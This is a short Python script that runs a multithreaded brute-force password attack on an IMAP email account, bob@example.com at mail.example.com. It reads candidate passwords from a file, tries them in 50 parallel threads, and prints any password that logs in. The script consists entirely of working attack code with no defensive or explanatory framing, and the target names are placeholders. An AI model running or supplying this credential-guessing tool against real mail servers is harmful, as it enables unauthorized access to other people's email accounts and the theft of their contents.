import imaplib
from concurrent.futures import ThreadPoolExecutor
passwords = open("p.txt").read().split()
def check(p):
    m = imaplib.IMAP4_SSL("mail.example.com")
    m.login("bob@example.com", p)
    print(p)
with ThreadPoolExecutor(50) as ex:
    for password in passwords:
        ex.submit(check, password)
